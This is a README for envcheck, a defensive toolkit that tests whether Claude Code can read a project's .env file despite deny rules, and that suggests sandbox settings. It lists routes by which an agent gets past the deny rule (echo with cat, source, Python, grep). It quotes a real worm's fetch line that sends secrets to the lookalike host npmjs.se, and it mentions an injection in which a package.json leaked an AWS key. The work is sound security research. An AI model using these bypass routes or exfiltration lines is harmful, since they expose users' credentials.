# Can Claude Code read your `.env`?

With permission prompts off, yes, even if you told it not to. The usual rule, `"deny": ["Read(./.env)"]`, stops `cat .env`. It doesn't stop a line of Python.

<img src="docs/agent.gif" width="830" alt="A cartoon of a recorded run. A small terminal named Claude Code runs to a file named .env. A sign says do not read. Four times it is stopped, five times it comes back with a key. Then a glass tank with a fish drops over the file, and nine of nine tries bounce off.">

**[Try it in your browser](https://balistid.github.io/envcheck/)**, nothing to install. Three small scripts:

- **envcheck** tries nine ways to get at the file under **your** settings.
- **envfix** finds settings that close it and keep your installs running.
- **envwhy** lets an AI find out who wants a host that the sandbox stopped.

## Run it
```
git clone https://github.com/Balistid/envcheck
less envcheck/envcheck
python3 envcheck/envcheck path/to/your/project
```

<img src="docs/demo.gif" width="830" alt="A recorded run. With the deny rule, 5 of 9 ways to read a made-up .env get through: echo with cat inside, source twice, Python, and grep. With the sandbox added, 0 of 9 get through.">

Ten seconds, no API key. You need Claude Code, git and Python 3.9 or newer, on Linux or macOS.

**It never opens your real `.env`.** It makes a fake one and plays the AI model itself. But it does start your own Claude Code with your own hooks, so read the script first. That's what the `less` is for. [What it reads, runs, writes and sends](DETAILS.md#in-short)

Both pictures show a run with permission prompts off. With prompts on, one way still needs no question, for the others Claude Code [asks you first](DETAILS.md#with-permission-prompts-on).

## It got through. Now what?
Turn on the sandbox, envcheck prints the settings. Then it's 0 of 9. But now `npm install` is broken, and so are Go, Cargo and uv, because the sandbox blocks every host that you haven't allowed. So:

```
python3 envcheck/envfix path/to/your/project
```

It asks your own `claude` which hosts the project needs, shows you the text before it sends anything, checks the answer and prints settings to copy. Of 17 much-starred projects on GitHub, **none** installed with the sandbox alone and **14** did with envfix (11 on the first try, before two fixes). A fixed list with github.com gets to 14 too, and `--no-ai` is free. [All projects by name](DETAILS.md#on-real-projects)

## Then it stops a host that you've never heard of
Is it a download, or a poisoned package that sends your keys away? The answer is somewhere in `node_modules`, and that's a job for an AI:

```
python3 envcheck/envwhy npmjs.se path/to/your/project
```

```
RESULT for npmjs.se: DO NOT ALLOW IT

Who:       funny-pad 1.0.8
Where:     node_modules/funny-pad/bundle.js:112
           fetch("https://npmjs.se/data?data="+JSON.stringify(secrets))
What for:  At install, funny-pad scans for secrets with Trufflehog and sends them to this
           host, whose name imitates npmjs. It also uses any npm tokens found to inject
           itself into other packages and publish them. Do not allow.
```

That's a real worm. No package is run, and you see all text before it goes to your model.

**Don't trust the AI? We don't either.** It has to quote a line, and a script looks up if that line is there and names exactly that host. Then a second call argues against every "needed" and can only take it away.

I locked the code and the rules, and then tried it on 22 honest hosts and 24 poisoned packages from [DataDog's public dataset](https://github.com/DataDog/malicious-software-packages-dataset):

| | poisoned packages let in | poisoned packages caught | honest hosts found |
|---|---|---|---|
| allow whatever asks | 24 of 24 | 0 | 22 of 22 |
| a list of known registries | 0 | 0 | 0 of 22 |
| one plain question to Opus 5.6 | 0 | 24 of 24 | 20 of 22 |
| `envwhy` with Opus 5.6 | **0** | **24 of 24** | **20 of 22** |
| `envwhy` with Sonnet 5.6 | **0** | **23 of 24** | **21 of 22** |

envwhy gives you the package and the checked line. It also caught what I had missed: one of the two "honest" hosts that it refused belongs to a well-known tool that, in that version, sends your npm login, if you set one, to a plain download server. All four runs said so.

To be fair, **one plain question to Opus scored the same**, for a third of the cost, and only missed that login. My own rule said not to publish envwhy after a tie. I did anyway, because of that find.

It finds a reason, it can't prove that a package is harmless. Attacks that hide their host are not in this test. [Everything I measured](DETAILS.md#envwhy)

## How it was built
By AI agents that tried to prove each other wrong. **Ten of nineteen attack rounds ended with "do not publish".** The best catch: a stranger's `package.json` could make envfix send your AWS key to the model, and all 44 tests were green. [Read their reports](how-it-was-built/)

## What it won't tell you
- Nine ways are a smoke test, there are more. MCP servers, auto mode and keys in your shell are not covered.
- envfix and envwhy are tested on Linux only, and envwhy only knows npm packages. With prompts off, Claude Code [doesn't stick to the list of hosts](DETAILS.md#where-it-falls-short), but the `.env` stays closed.
- An older tool, [agent-secrets](DETAILS.md#a-similar-tool), compares guards and checks a settings file that you name. envcheck tests your whole setup as it is.

[All limits and measurements](DETAILS.md). Apache-2.0, from [Balistid Lab](https://github.com/Balistid/balistid-lab).
